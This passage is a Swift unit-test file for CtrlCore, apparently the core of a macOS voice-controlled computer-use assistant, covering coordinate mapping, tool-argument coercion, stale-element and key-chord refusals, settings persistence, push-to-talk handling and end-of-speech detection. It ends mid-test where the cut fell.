import CtrlCore
import Foundation
import Testing

@Suite("CtrlCore")
struct CtrlCoreTests {
    // MARK: - Mapping & norm1000

    @Test("norm1000 maps accurately to global points and screenshot pixels")
    func norm1000Mapping() {
        let display = DisplayGeometry(id: 1, x: 100, y: 50, widthPt: 1440, heightPt: 900, scale: 2.0)
        let mapping = Mapping(shotW: 1280, shotH: 800, display: display)

        let topLeft = mapping.norm1000ToGlobal(0, 0)
        #expect(topLeft.x == 100.0)
        #expect(topLeft.y == 50.0)

        let center = mapping.norm1000ToGlobal(500, 500)
        #expect(center.x == 820.0)
        #expect(center.y == 500.0)

        // Matches empirical S5 trial: raw=[909, 23] on 1280x800 -> shot=[1163.52, 18.4]
        let shot = mapping.norm1000ToShot(909, 23)
        #expect(abs(shot.x - 1163.52) < 0.01)
        #expect(abs(shot.y - 18.4) < 0.01)

        // Round-trip global -> norm1000
        let roundTrip = mapping.globalToNorm1000(center.x, center.y)
        #expect(roundTrip?.x == 500)
        #expect(roundTrip?.y == 500)
        #expect(mapping.globalToNorm1000(0, 0) == nil)
    }

    @Test("CaptureGeometry.cropRegion clips and pads window bounds")
    func cropRegion() {
        let display = DisplayGeometry(id: 1, x: 0, y: 0, widthPt: 1512, heightPt: 982, scale: 2)
        let crop = CaptureGeometry.cropRegion(
            windows: [(x: 100, y: 120, w: 800, h: 600)],
            display: display,
            pad: 8
        )
        #expect(crop == DisplayGeometry(id: 1, x: 92, y: 112, widthPt: 816, heightPt: 616, scale: 2))
    }

    // MARK: - Defensive JSON Coercion

    @Test("ToolArguments coerces Python-style stringified bools and numbers from qwen4")
    func defensiveCoercion() throws {
        let args = ToolArguments([
            "submit": .string("True"),
            "dry": .string("False"),
            "flag1": .int(1),
            "flag0": .int(0),
            "element_id": .string("4"),
            "x": .string("909.5"),
            "text": .string("V100 FlashAttention"),
        ])

        #expect(try args.requireBool("submit") == true)
        #expect(try args.requireBool("dry") == false)
        #expect(try args.requireBool("flag1") == true)
        #expect(try args.requireBool("flag0") == false)
        #expect(try args.requireInt("element_id") == 4)
        #expect(try args.requireDouble("x") == 909.5)
        #expect(try args.requireString("text") == "V100 FlashAttention")
    }

    @Test("ToolArguments rejects invalid types, oversized doubles, and missing required keys loudly (#8)")
    func coercionRejectsGarbage() {
        let args = ToolArguments([
            "submit": .string("maybe"),
            "element_id": .string("not-a-number"),
            "huge_double": .double(Double(Int.max)),
            "huge_exp": .double(1e20),
            "huge_str": .string("9223372036854775808"),
        ])

        #expect(throws: ToolArgError.self) {
            _ = try args.requireBool("submit")
        }
        #expect(throws: ToolArgError.self) {
            _ = try args.requireInt("element_id")
        }
        #expect(throws: ToolArgError.self) {
            _ = try args.requireInt("huge_double")
        }
        #expect(throws: ToolArgError.self) {
            _ = try args.requireInt("huge_exp")
        }
        #expect(throws: ToolArgError.self) {
            _ = try args.requireInt("huge_str")
        }
        #expect(throws: ToolArgError.missingRequired("table_id")) {
            _ = try args.requireString("table_id")
        }
    }

    // MARK: - ElementTable, Ordering, Hash & Staleness

    @Test("A control that moved is still the same control, one with a new label only for anything but pressing, and one that is gone or something else is refused")
    func elementStaleness() {
        let then = ElementSnapshot(role: "AXButton", name: "Allow", frame: [100, 200, 80, 30], enabled: true, pid: 42)
        func refusal(pressing: Bool = true, _ change: (inout ElementSnapshot) -> Void) -> String? {
            var now = then
            change(&now)
            return ElementCheck.refusal(then, now, pressing: pressing)
        }
        #expect(refusal { _ in } == nil)
        #expect(refusal { $0.frame = [150, 900, 80, 60] } == nil)
        #expect(refusal { $0.name = "Delete" } == "its label has changed")
        #expect(refusal(pressing: false) { $0.name = "Delete" } == nil)
        #expect(refusal(pressing: false) { $0.role = "AXTextField" } == "it is now a AXTextField, not a AXButton")
        #expect(refusal(pressing: false) { $0.pid = 99 } == "it belongs to another process now")
        #expect(ElementCheck.refusal(then, nil, pressing: false) == "it is gone")
    }

    @Test("ElementOrdering prioritizes transient sheets/dialogs and produces stable table hashes")
    func elementOrderingAndHash() {
        let bg = ElementEntry(
            info: AXElementInfo(role: "AXButton", title: "Background", x: 10, y: 10, w: 50, h: 20),
            actionable: true,
            snapshot: ElementSnapshot(role: "AXButton", name: "Background", frame: [10, 10, 50, 20], enabled: true, pid: 1),
            ref: "bg"
        )
        let sheet = ElementEntry(
            info: AXElementInfo(role: "AXButton", title: "Allow", x: 300, y: 400, w: 60, h: 24, layer: "sheet"),
            actionable: true,
            snapshot: ElementSnapshot(role: "AXButton", name: "Allow", frame: [300, 400, 60, 24], enabled: true, pid: 1),
            ref: "sheet"
        )

        let (ordered, cut) = ElementOrdering.numbered([bg, sheet], limit: 10)
        #expect(!cut)
        #expect(ordered.count == 2)
        #expect(ordered[0].info.title == "Allow")
        #expect(ordered[0].info.n == 1)
        #expect(ordered[1].info.title == "Background")
        #expect(ordered[1].info.n == 2)

        let h1 = ElementOrdering.tableHash(of: ordered.map(\.info))
        let h2 = ElementOrdering.tableHash(of: ordered.map(\.info))
        #expect(h1 == h2)
        #expect(h1.count == 16)

        // Compact prompt format omits pixel coordinates (@(...))
        let formatted = ElementOrdering.formatPromptTable(
            tableID: "e1",
            appName: "Safari",
            bundleID: "com.apple.Safari",
            elements: ordered.map(\.info),
            truncated: false
        )
        #expect(!formatted.contains("@("))
        #expect(formatted.contains("#1 Button [sheet] \"Allow\""))
        #expect(formatted.contains("#2 Button \"Background\""))

        // Unchanged table points at the NEW table ID so moved windows never hit stale frames!
        let unchanged = ElementOrdering.formatPromptDelta(
            previousTableID: "e1",
            previousElements: ordered.map(\.info),
            newTableID: "e2",
            appName: "Safari",
            bundleID: "com.apple.Safari",
            newElements: ordered.map(\.info),
            truncated: false
        )
        #expect(unchanged == "AX unchanged (use e2)")

        // Small edit produces a compact diff instead of resending every row
        let fourItems: [AXElementInfo] = [
            AXElementInfo(role: "AXButton", title: "Back", x: 10, y: 10, w: 30, h: 20, n: 1),
            AXElementInfo(role: "AXButton", title: "Forward", x: 50, y: 10, w: 30, h: 20, n: 2),
            AXElementInfo(role: "AXButton", title: "Reload", x: 90, y: 10, w: 30, h: 20, n: 3),
            AXElementInfo(role: "AXTextField", placeholder: "Search", x: 140, y: 10, w: 200, h: 24, n: 4),
        ]
        var updatedFour = fourItems
        updatedFour[3].value = "sfnx"
        let diff = ElementOrdering.formatPromptDelta(
            previousTableID: "e1",
            previousElements: fourItems,
            newTableID: "e2",
            appName: "Safari",
            bundleID: "com.apple.Safari",
            newElements: updatedFour,
            truncated: false
        )
        #expect(diff.hasPrefix("AX diff e2 (from e1"))
        #expect(diff.contains("+ #4 TextField ph=\"Search\" val=\"sfnx\""))
        #expect(!diff.contains("Back"))
    }

    // MARK: - Keys, EventPlanner & Safety

    @Test("Keys parses combos and refuses macOS session lock/logout chords")
    func keysAndRefusedChords() {
        #expect(Keys.parseCombo("cmd+shift+t") == ["cmd", "shift", "t"])
        #expect(Keys.parseCombo("⌘+Return") == ["cmd", "return"])
        #expect(Keys.parseCombo("ctrl+cmd+q") == ["control", "cmd", "q"])
        #expect(Keys.isRefusedSessionChord(["control", "cmd", "q"]))
        #expect(Keys.isRefusedSessionChord(["control", "cmd", "a", "q"])) // subset matching catches extra keys!
        #expect(Keys.isRefusedSessionChord(["rightcmd", "option", "escape"]))
        #expect(!Keys.isRefusedSessionChord(["cmd", "l"]))
    }

    @Test("ParsedCLIArgs stops flag parsing at first positional and clamps huge limits")
    func cliArgParserSafety() throws {
        let parsed = try ParsedCLIArgs.parse(
            ["--url", "http://localhost:8080/v1", "check", "--live", "status"],
            booleanFlags: ["--live", "--dry-run", "--no-ax"],
            valueFlags: ["--url", "--model"]
        )
        #expect(!parsed.hasFlag("--live"))
        #expect(parsed.positionals == ["check", "--live", "status"])

        let explicit = try ParsedCLIArgs.parse(
            ["--live", "--", "--no-ax", "hello"],
            booleanFlags: ["--live", "--no-ax"],
            valueFlags: []
        )
        #expect(explicit.hasFlag("--live"))
        #expect(!explicit.hasFlag("--no-ax"))
        #expect(explicit.positionals == ["--no-ax", "hello"])

        #expect(ParsedCLIArgs.clampedLimit("999999999999999999", default: 50) == 150)
        #expect(ParsedCLIArgs.clampedLimit("-5", default: 50) == 1)
    }

    @Test("Settings missing from what was saved keep their defaults")
    func settingsForwardCompatibility() throws {
        let host = try JSONDecoder().decode(HostSettings.self, from: Data(#"{"modelID":"custom-model-v2"}"#.utf8))
        var expectedHost = HostSettings()
        expectedHost.modelID = "custom-model-v2"
        #expect(host == expectedHost)

        let saved = #"{"pushToTalkTrigger":{"rightControl":{}},"microphoneDeviceUID":"BuiltInMicrophoneDevice"}"#
        let client = try JSONDecoder().decode(ClientSettings.self, from: Data(saved.utf8))
        var expectedClient = ClientSettings()
        expectedClient.pushToTalkTrigger = .rightControl
        expectedClient.microphoneDeviceUID = "BuiltInMicrophoneDevice"
        #expect(client == expectedClient)
    }

    @Test("Every setting survives being saved and loaded, so a new one cannot be forgotten")
    func everySettingIsRead() throws {
        var host = HostSettings()
        host.apiProtocol = .anthropic
        host.serverBaseURL = URL(string: "http://elsewhere/v1")!
        host.modelID = "m"
        host.thinkingMode = .off
        host.thinkingParameterStyle = .standard
        host.coordinateSpace = .pixels
        host.excludedBundleIDs = ["a"]
        host.maxScreenshotEdge = 3
        host.jpegQuality = 0.4
        host.ttsEnabled = false
        host.ttsBackend = .appleSystem
        host.ttsParadeeVoice = "am_puck"
        host.ttsRate = 1.5
        host.ttsServerURL = URL(string: "http://speech/v1")
        host.ttsServerModel = "tts"
        host.ttsServerVoice = "v"
        try expectEverySettingIsKept(host)

        var client = ClientSettings()
        client.sttBackend = .openAICompatible
        client.sttServerURL = URL(string: "http://speech/v1")
        client.sttModelID = "stt"
        client.sttLocaleIdentifier = "fr_FR"
        client.sttTimeoutSeconds = 4
        client.pushToTalkTrigger = .customCombo("option+v")
        client.modifierHoldThresholdMs = 5
        client.commandBarShortcut = "option+b"
        client.microphoneDeviceID = 6
        client.microphoneDeviceUID = "mic"
        client.liveVADEnabled = true
        client.vadSensitivity = 0.7
        client.vadSilenceMs = 8
        client.ttsVoiceIdentifier = "voice"
        client.showAnswerPanelWithTTS = false
        try expectEverySettingIsKept(client)
    }

    private func expectEverySettingIsKept<Settings: StoredSettings>(_ settings: Settings) throws {
        let data = try JSONEncoder().encode(settings)
        #expect(try JSONDecoder().decode(Settings.self, from: data) == settings)
        let defaults = Dictionary(uniqueKeysWithValues: Mirror(reflecting: Settings()).children.map { ($0.label, "\($0.value)") })
        for (name, value) in Mirror(reflecting: settings).children {
            #expect(defaults[name] != "\(value)", "give \(name ?? "?") a value of its own in this test")
        }
    }

    @Test("Each half takes its own part of settings saved together, and from then on keeps its own")
    func settingsSavedTogether() throws {
        let backing = InMemoryConfigBacking()
        let together = #"{"schemaVersion":2,"modelID":"m","ttsRate":1.5,"vadSilenceMs":900,"usesRemoteCore":true}"#
        backing.writeData(Data(together.utf8), forKey: "ctrl.config.v1")
        let host = HostSettingsStore(backing: backing)
        let client = ClientSettingsStore(backing: backing)
        #expect(host.load().modelID == "m")
        #expect(host.load().ttsRate == 1.5)
        #expect(client.load().vadSilenceMs == 900)

        try host.update { $0.modelID = "n" }
        try client.update { $0.vadSilenceMs = 1000 }
        #expect(host.load().modelID == "n" && host.load().ttsRate == 1.5)
        #expect(client.load().vadSilenceMs == 1000)
        #expect(backing.readData(forKey: "ctrl.config.v1") == Data(together.utf8), "an older ctrl can still read it")
    }

    @Test("Settings saved with the Pocket TTS voice move to Paradee and keep everything else")
    func configMovesPocketTTSToParadee() throws {
        let saved = """
        {"modelID":"my-model","ttsBackend":"pocket_tts","ttsPocketLanguage":"english_18m_2026-10","ttsPocketVoice":"mary","ttsRate":1.5}
        """
        let decoded = try JSONDecoder().decode(HostSettings.self, from: Data(saved.utf8))
        #expect(decoded.ttsBackend == .paradee)
        #expect(decoded.ttsRate == 1.5)
        #expect(decoded.modelID == "my-model")

        let resaved = try JSONDecoder().decode(HostSettings.self, from: JSONEncoder().encode(decoded))
        #expect(resaved == decoded)
        #expect(throws: DecodingError.self) {
            try JSONDecoder().decode(HostSettings.self, from: Data(#"{"ttsBackend":"no_such_voice"}"#.utf8))
        }
    }

    // MARK: - PushToTalkStateMachine (Bare ⌃ Control + Chord Safety)

    @Test("PushToTalk bare Control triggers after hold threshold and finishes cleanly on release")
    func pttBareControlHoldAndRelease() {
        var sm = PushToTalkStateMachine(trigger: .controlKey, holdThresholdMs: 180)
        let ctrlFlag: UInt64 = 0x0004_0000

        #expect(sm.handle(.flagsChanged(flags: ctrlFlag, keyCode: 59, time: 1.00)) == .beginPreCapture)
        #expect(sm.handle(.tick(time: 1.10)) == .none) // too early
        #expect(sm.handle(.tick(time: 1.19)) == .startListening)
        #expect(sm.handle(.flagsChanged(flags: 0, keyCode: 59, time: 2.50)) == .finishListening)
        #expect(sm.state == .idle)
    }

    @Test("PushToTalk bare Control aborts cleanly on Ctrl+C, Ctrl+Click, Ctrl+Cmd, and quick tap")
    func pttBareControlChordSafety() {
        var sm = PushToTalkStateMachine(trigger: .controlKey, holdThresholdMs: 180)
        let ctrlFlag: UInt64 = 0x0004_0000
        let cmdFlag: UInt64 = 0x0010_0000

        // Ctrl+C never enters listening
        #expect(sm.handle(.flagsChanged(flags: ctrlFlag, keyCode: 59, time: 1.00)) == .beginPreCapture)
        #expect(sm.handle(.keyDown(keyCode: 8, flags: ctrlFlag, time: 1.05)) == .cancelPreCapture) // 'c'
        #expect(sm.handle(.tick(time: 1.50)) == .none)
        #expect(sm.handle(.flagsChanged(flags: 0, keyCode: 59, time: 1.60)) == .none)

        // Ctrl+Click aborts cleanly
        #expect(sm.handle(.flagsChanged(flags: ctrlFlag, keyCode: 59, time: 2.00)) == .beginPreCapture)
        #expect(sm.handle(.mouseDown(time: 2.04)) == .cancelPreCapture)
        #expect(sm.handle(.flagsChanged(flags: 0, keyCode: 59, time: 2.20)) == .none)

        // Ctrl+Cmd aborts cleanly
        #expect(sm.handle(.flagsChanged(flags: ctrlFlag, keyCode: 59, time: 3.00)) == .beginPreCapture)
        #expect(sm.handle(.flagsChanged(flags: ctrlFlag | cmdFlag, keyCode: 55, time: 3.05)) == .cancelPreCapture)
        #expect(sm.handle(.flagsChanged(flags: 0, keyCode: 59, time: 3.20)) == .none)

        // Quick tap < 180 ms cancels pre-capture without listening
        #expect(sm.handle(.flagsChanged(flags: ctrlFlag, keyCode: 59, time: 4.00)) == .beginPreCapture)
        #expect(sm.handle(.flagsChanged(flags: 0, keyCode: 59, time: 4.08)) == .cancelPreCapture)
        #expect(sm.state == .idle)
    }

    @Test("PushToTalk respects Left-only vs Right-only Control and custom combos")
    func pttLeftRightAndCustom() {
        var rightOnly = PushToTalkStateMachine(trigger: .rightControl, holdThresholdMs: 100)
        let ctrlFlag: UInt64 = 0x0004_0000
        #expect(rightOnly.handle(.flagsChanged(flags: ctrlFlag, keyCode: 59, time: 1.0)) == .none) // Left ignored
        #expect(rightOnly.handle(.flagsChanged(flags: ctrlFlag, keyCode: 62, time: 1.0)) == .beginPreCapture) // Right accepted

        var custom = PushToTalkStateMachine(trigger: .customCombo("option+space"), holdThresholdMs: 180)
        let optFlag: UInt64 = 0x0008_0000
        #expect(custom.handle(.keyDown(keyCode: 49, flags: optFlag, time: 1.0)) == .startListening)
        #expect(custom.handle(.keyUp(keyCode: 49, flags: optFlag, time: 2.0)) == .finishListening)
    }

    // MARK: - HeldKeyCheck

    @Test("HeldKeyCheck keeps a press going for as long as the key is down, and ends it once the key is up")
    func heldKeyLongHold() {
        var check = HeldKeyCheck()
        check.pressBegan(at: 0)
        for second in stride(from: 0.0, through: 600, by: 0.25) {
            #expect(check.read(isDown: true, at: second) == .held)
        }
        #expect(check.read(isDown: false, at: 600.25) == .held) // the hook may be about to report it
        #expect(check.read(isDown: false, at: 600.50) == .released)
    }

    @Test("HeldKeyCheck ignores a single up reading")
    func heldKeyGlitch() {
        var check = HeldKeyCheck()
        check.pressBegan(at: 0)
        for start in stride(from: 0.0, to: 10, by: 0.5) {
            #expect(check.read(isDown: true, at: start) == .held)
            #expect(check.read(isDown: false, at: start + 0.25) == .held)
        }
    }

    @Test("HeldKeyCheck ends a press whose key cannot be read only after the limit")
    func heldKeyUnreadable() {
        var check = HeldKeyCheck()
        check.pressBegan(at: 100)
        #expect(check.read(isDown: false, at: 100) == .held)
        #expect(check.read(isDown: false, at: 129.9) == .held)
        #expect(check.read(isDown: false, at: 130) == .unreadableLimitReached)

        // The previous press must not vouch for this one.
        #expect(check.read(isDown: true, at: 131) == .held)
        check.pressBegan(at: 200)
        #expect(check.read(isDown: false, at: 200.25) == .held)
        #expect(check.read(isDown: false, at: 200.50) == .held)
    }

    @Test("HeldKeyCheck does not end a long press because ctrl typed something during it")
    func heldKeyOwnTyping() {
        var check = HeldKeyCheck()
        check.pressBegan(at: 0)
        #expect(check.read(isDown: true, at: 0) == .held)
        check.distrustReadings(at: 45)
        #expect(check.read(isDown: false, at: 45.25) == .held)
        #expect(check.read(isDown: false, at: 45.50) == .held)
        #expect(check.read(isDown: true, at: 45.75) == .held)
        #expect(check.read(isDown: false, at: 50.00) == .held)
        #expect(check.read(isDown: false, at: 50.25) == .released)
    }

    @Test("PushToTalk ends from any state when its release was never reported")
    func pttReleaseUnseen() {
        let ctrlFlag: UInt64 = 0x0004_0000
        var sm = PushToTalkStateMachine(trigger: .controlKey, holdThresholdMs: 180)
        #expect(sm.releaseUnseen() == .none)

        _ = sm.handle(.flagsChanged(flags: ctrlFlag, keyCode: 59, time: 1.0))
        #expect(sm.releaseUnseen() == .cancelPreCapture)
        #expect(sm.state == .idle)

        _ = sm.handle(.flagsChanged(flags: ctrlFlag, keyCode: 59, time: 2.0))
        #expect(sm.handle(.tick(time: 2.2)) == .startListening)
        #expect(sm.releaseUnseen() == .finishListening)
        #expect(sm.handle(.flagsChanged(flags: 0, keyCode: 59, time: 2.4)) == .none) // reported late after all

        _ = sm.handle(.flagsChanged(flags: ctrlFlag, keyCode: 59, time: 3.0))
        _ = sm.handle(.keyDown(keyCode: 8, flags: ctrlFlag, time: 3.1))
        #expect(sm.state == .abortedChord)
        #expect(sm.releaseUnseen() == .none)
        #expect(sm.handle(.flagsChanged(flags: ctrlFlag, keyCode: 59, time: 4.0)) == .beginPreCapture)
    }

    @Test("PushToTalk reads whether its trigger is held for modifiers and custom combos")
    func pttTriggerHeld() {
        let control: UInt64 = 0x0004_0000, option: UInt64 = 0x0008_0000, fn: UInt64 = 0x0080_0000
        let noKeys: (UInt16) -> Bool = { _ in false }
        for (trigger, flag) in [(PushToTalkTrigger.controlKey, control), (.leftControl, control), (.rightControl, control),
                                (.rightOption, option), (.fnKey, fn)] {
            let sm = PushToTalkStateMachine(trigger: trigger)
            #expect(sm.isTriggerHeld(flags: flag, isKeyDown: noKeys))
            #expect(!sm.isTriggerHeld(flags: 0, isKeyDown: noKeys))
        }
        let combo = PushToTalkStateMachine(trigger: .customCombo("option+space"))
        #expect(combo.isTriggerHeld(flags: option, isKeyDown: { $0 == 49 }))
        #expect(!combo.isTriggerHeld(flags: option, isKeyDown: noKeys))
        #expect(!combo.isTriggerHeld(flags: 0, isKeyDown: { $0 == 49 }))
    }

    // MARK: - ListeningGate

    @Test("ListeningGate chimes as soon as the microphone is ready, and listens when the chime ends")
    func gateChimesEarly() {
        var gate = ListeningGate(chimeTimeoutSeconds: 0.6, silenceLimitSeconds: 1)
        #expect(gate.micBecameReady(at: 0) == false) // nothing is being pressed
        let press = gate.arm()
        #expect(gate.micBecameReady(at: 1.00) == true)
        #expect(gate.micBecameReady(at: 1.01) == false)
        #expect(gate.isAwaitingAudio)
        #expect(gate.audioArrived(at: 1.10, micReady: true) == .drop)
        #expect(!gate.isAwaitingAudio)
        #expect(gate.chimeEnded(press: press) == true)
        #expect(gate.audioArrived(at: 1.30, micReady: true) == .keep)
    }

    @Test("ListeningGate does not listen until real audio arrives, even after an early chime")
    func gateChimedWithoutAudio() {
        var gate = ListeningGate(chimeTimeoutSeconds: 0.6, silenceLimitSeconds: 1)
        let press = gate.arm()
        #expect(gate.micBecameReady(at: 1.0) == true)
        #expect(gate.chimeEnded(press: press) == false)
        #expect(!gate.isOpen)
        #expect(gate.isAwaitingAudio)
        #expect(gate.audioArrived(at: 5.0, micReady: true) == .keepAfterChime)
        #expect(gate.isOpen)
        #expect(gate.audioArrived(at: 5.1, micReady: true) == .keep)
    }

    @Test("ListeningGate holds the chime while a Bluetooth headset still sends silence")
    func gateWaitsForSound() {
        for reportedEarly in [true, false] {
            var gate = ListeningGate(chimeTimeoutSeconds: 0.6, silenceLimitSeconds: 1)
            let press = gate.arm()
            #expect(gate.audioArrived(at: 1.0, micReady: false) == .drop)
            #expect(gate.audioArrived(at: 1.2, micReady: false) == .drop)
            #expect(gate.isAwaitingAudio)
            #expect(gate.chimeEnded(press: press) == false)
            if reportedEarly {
                #expect(gate.micBecameReady(at: 1.25) == true)
                #expect(gate.audioArrived(at: 1.3, micReady: true) == .drop)
            } else {
                #expect(gate.audioArrived(at: 1.3, micReady: true) == .playChime)
                #expect(gate.micBecameReady(at: 1.31) == false)
            }
            #expect(gate.chimeEnded(press: press) == true)
            #expect(gate.audioArrived(at: 1.5, micReady: true) == .keep)
        }
    }

    @Test("ListeningGate chimes and reports it when the microphone never makes a sound")
    func gateSilentMicrophone() {
        var gate = ListeningGate(chimeTimeoutSeconds: 0.6, silenceLimitSeconds: 1)
        for start in [1.0, 50.0] {
            let press = gate.arm()
            #expect(gate.audioArrived(at: start, micReady: false) == .drop)
            #expect(gate.audioArrived(at: start + 0.99, micReady: false) == .drop)
            #expect(gate.audioArrived(at: start + 1, micReady: false) == .playChimeDespiteSilence)
            #expect(gate.audioArrived(at: start + 1.1, micReady: false) == .drop)
            #expect(gate.chimeEnded(press: press) == true)
            #expect(gate.audioArrived(at: start + 1.3, micReady: false) == .keep)
        }
    }

    @Test("ListeningGate chimes on first audio, drops audio during the chime, and keeps everything after it")
    func listeningGateHappyPath() {
        var gate = ListeningGate(chimeTimeoutSeconds: 0.6, silenceLimitSeconds: 1)
        #expect(gate.audioArrived(at: 0.5, micReady: true) == .drop) // not armed

        let press = gate.arm()
        #expect(!gate.isOpen)
        #expect(gate.isAwaitingAudio)
        #expect(gate.audioArrived(at: 1.00, micReady: true) == .playChime)
        #expect(!gate.isAwaitingAudio)
        #expect(gate.audioArrived(at: 1.10, micReady: true) == .drop)
        #expect(gate.audioArrived(at: 1.20, micReady: true) == .drop)
        #expect(gate.chimeEnded(press: press) == true)
        #expect(gate.isOpen)
        #expect(gate.audioArrived(at: 1.25, micReady: true) == .keep)
        #expect(gate.audioArrived(at: 9.00, micReady: true) == .keep)
        #expect(gate.chimeEnded(press: press) == false) // opens once
    }

    @Test("ListeningGate opens and reports a stall when the chime never signals its end")
    func listeningGateStalledChime() {
        var gate = ListeningGate(chimeTimeoutSeconds: 0.6, silenceLimitSeconds: 1)
        _ = gate.arm()
        #expect(gate.audioArrived(at: 1.00, micReady: true) == .playChime)
        #expect(gate.audioArrived(at: 1.59, micReady: true) == .drop)
        #expect(gate.audioArrived(at: 1.60, micReady: true) == .keepAfterStall)
        #expect(gate.isOpen)
        #expect(gate.audioArrived(at: 1.70, micReady: true) == .keep)
    }

    @Test("ListeningGate ignores a chime callback left over from an earlier press")
    func listeningGateStaleCallback() {
        var gate = ListeningGate(chimeTimeoutSeconds: 0.6, silenceLimitSeconds: 1)
        let first = gate.arm()
        #expect(gate.audioArrived(at: 1.00, micReady: true) == .playChime)
        gate.close()
        #expect(gate.chimeEnded(press: first) == false)
        #expect(!gate.isOpen)

        let second = gate.arm()
        #expect(gate.audioArrived(at: 2.00, micReady: true) == .playChime)
        #expect(gate.chimeEnded(press: first) == false)
        #expect(gate.audioArrived(at: 2.10, micReady: true) == .drop)
        #expect(gate.chimeEnded(press: second) == true)
        #expect(gate.audioArrived(at: 2.20, micReady: true) == .keep)
    }

    @Test("ListeningGate chimes again when re-armed after the audio engine stopped under the first chime")
    func listeningGateRearm() {
        var gate = ListeningGate(chimeTimeoutSeconds: 0.6, silenceLimitSeconds: 1)
        let stopped = gate.arm()
        #expect(gate.audioArrived(at: 1.00, micReady: true) == .playChime)

        let restarted = gate.arm()
        #expect(gate.chimeEnded(press: stopped) == false)
        #expect(gate.audioArrived(at: 9.00, micReady: true) == .playChime)
        #expect(gate.chimeEnded(press: restarted) == true)
        #expect(gate.audioArrived(at: 9.20, micReady: true) == .keep)
    }

    // MARK: - LocalEOSDetector

    @Test("LocalEOSDetector detects speech onset, ignores brief clicks, and fires EOS after trailing silence")
    func localEOSDetectorBehavior() {
        var eos = LocalEOSDetector(sensitivity: 0.5, silenceTimeoutMs: 600, minSpeechDurationMs: 200, onsetFramesRequired: 2)

        // Ambient silence frames keep phase idle (realistic quiet macOS mic ~0.0006 RMS)
        for i in 0..<5 {
            #expect(eos.feed(rms: 0.0006, at: Double(i) * 0.04) == .none)
        }

        // Single-frame desk click does not trigger
        #expect(eos.feed(rms: 0.08, at: 0.24) == .none)
        #expect(eos.feed(rms: 0.0006, at: 0.28) == .none)
        #expect(eos.phase == .idle)

        // Realistic MacBook/desk mic speech (~0.011 RMS) triggers onset and ends cleanly after trailing silence
        #expect(eos.feed(rms: 0.011, at: 1.00) == .none)
        #expect(eos.feed(rms: 0.013, at: 1.04) == .speechStarted)
        for step in 1...10 {
            #expect(eos.feed(rms: 0.010, at: 1.04 + Double(step) * 0.04) == .none) // speech until 1.44s
        }
        // Trailing silence
        #expect(eos.feed(rms: 0.0006, at: 1.70) == .none)
        let end = eos.feed(rms: 0.0006, at: 2.10) // 0.66s after last voice
        if case .speechEnded(let dur) = end {
            #expect(dur > 1.0)
        } else {
            Issue.record("Expected speechEnded after trailing silence, got \(end)")
        }
        #expect(eos.phase == .idle)
    }

    @Test("LocalEOSDetector adaptive pause keeps 0.8s floor for short commands, stretches for long dictation, and never discards soft-ending speech at high sensitivity (#13)")
    func localEOSSurvivesMidClausePause() {
        var eos = LocalEOSDetector() // default sensitivity=0.5, silenceTimeoutMs=800

        // Verify the adaptive curve directly at default 800 ms anchor (floor = 0.80 s)
        #expect(abs(eos.adaptiveSilenceTimeout(forActiveSpeechSeconds: 0.8) - 0.80) < 0.001)
        #expect(abs(eos.adaptiveSilenceTimeout(forActiveSpeechSeconds: 0.8, transcriptFinal: true) - 0.68) < 0.001)
        #expect(abs(eos.adaptiveSilenceTimeout(forActiveSpeechSeconds: 3.0) - 0.944) < 0.01)
        #expect(abs(eos.adaptiveSilenceTimeout(forActiveSpeechSeconds: 4.0) - 1.04) < 0.001)
        #expect(abs(eos.adaptiveSilenceTimeout(forActiveSpeechSeconds: 10.0) - 1.80) < 0.001)
        // `isFinal` must NOT trim long dictation (>= 3.0 s)
        #expect(eos.adaptiveSilenceTimeout(forActiveSpeechSeconds: 6.0, transcriptFinal: true) == eos.adaptiveSilenceTimeout(forActiveSpeechSeconds: 6.0, transcriptFinal: false))

        // Hard cap at 2.2 s even when user sets vadSilenceMs = 1500 ms
        let slowEOS = LocalEOSDetector(silenceTimeoutMs: 1500)
        #expect(slowEOS.adaptiveSilenceTimeout(forActiveSpeechSeconds: 12.0) == 2.20)

        // 1. Short command (~0.8 s) preserves the full 0.8 s pause (does not cut off at 0.72 s!)
        for i in 0..<4 {
            #expect(eos.feed(rms: 0.0006, at: Double(i) * 0.04) == .none)
        }
        #expect(eos.feed(rms: 0.012, at: 0.20) == .none)
        #expect(eos.feed(rms: 0.014, at: 0.24) == .speechStarted)
        for step in 1...18 {
            let rms = (step % 2 == 0) ? 0.014 : 0.007
            #expect(eos.feed(rms: rms, at: 0.24 + Double(step) * 0.04) == .none) // last voice at 0.96s (span=0.72s)
        }
        #expect(eos.feed(rms: 0.0006, at: 1.68) == .none) // 720ms silence: still open!
        if case .speechEnded = eos.feed(rms: 0.0006, at: 1.80) { // 840ms silence: closed cleanly
            // expected
        } else {
            Issue.record("Expected short command to close cleanly at 840ms silence")
        }

        // 2. Long multi-clause dictation (~7 s) survives a 1.2 s mid-thought pause even with `isFinal = true`!
        var longEOS = LocalEOSDetector()
        for i in 0..<4 {
            #expect(longEOS.feed(rms: 0.0006, at: Double(i) * 0.04) == .none)
        }
        #expect(longEOS.feed(rms: 0.012, at: 0.20) == .none)
        #expect(longEOS.feed(rms: 0.015, at: 0.24) == .speechStarted)
        for step in 1...180 {
            let rms = (step % 3 == 0) ? 0.005 : 0.016
            #expect(longEOS.feed(rms: rms, at: 0.24 + Double(step) * 0.04) == .none)
        }
        longEOS.noteTranscriptUpdate(isFinal: true)
        for step in 1...30 {
            #expect(longEOS.feed(rms: 0.0006, at: 7.44 + Double(step) * 0.04) == .none)
        }
        for step in 1...20 {
            let rms = (step % 2 == 0) ? 0.015 : 0.006
            #expect(longEOS.feed(rms: rms, at: 8.68 + Double(step) * 0.04) == .none)
        }
        #expect(longEOS.feed(rms: 0.0006, at: 10.88) == .none)
        if case .speechEnded(let dur) = longEOS.feed(rms: 0.0006, at: 11.30) {
            #expect(dur > 10.0)
        } else {
            Issue.record("Expected long dictation to end cleanly after 1.82s trailing silence")
        }

        // 3. Finding #13: High sensitivity (0.9) + long dictation trailing off into steady room noise MUST end as `.speechEnded`, NEVER `.falseTriggerDiscarded`!
        var highSensEOS = LocalEOSDetector(sensitivity: 0.9, silenceTimeoutMs: 1000)
        for i in 0..<4 {
            #expect(highSensEOS.feed(rms: 0.001, at: Double(i) * 0.04) == .none)
        }
        #expect(highSensEOS.feed(rms: 0.015, at: 0.20) == .none)
        #expect(highSensEOS.feed(rms: 0.018, at: 0.24) == .speechStarted)
        // 11 seconds of real modulated speech
        for step in 1...275 {
            let rms = (step % 3 == 0) ? 0.004 : 0.018
